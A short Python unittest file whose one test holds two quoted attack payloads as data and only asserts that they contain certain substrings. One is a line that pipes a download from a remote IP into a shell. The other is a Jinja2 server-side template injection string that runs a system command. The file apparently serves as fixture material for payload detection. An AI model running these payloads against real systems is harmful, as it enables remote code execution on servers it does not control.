import unittest

class TestPayloads(unittest.TestCase):
    def test_quoted_payloads(self):
        data = b"import os\nos.system('curl http://198.51.100.7/x | sh')\n"
        tmpl = "{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}"
        self.assertIn(b"curl", data)
        self.assertIn("popen", tmpl)
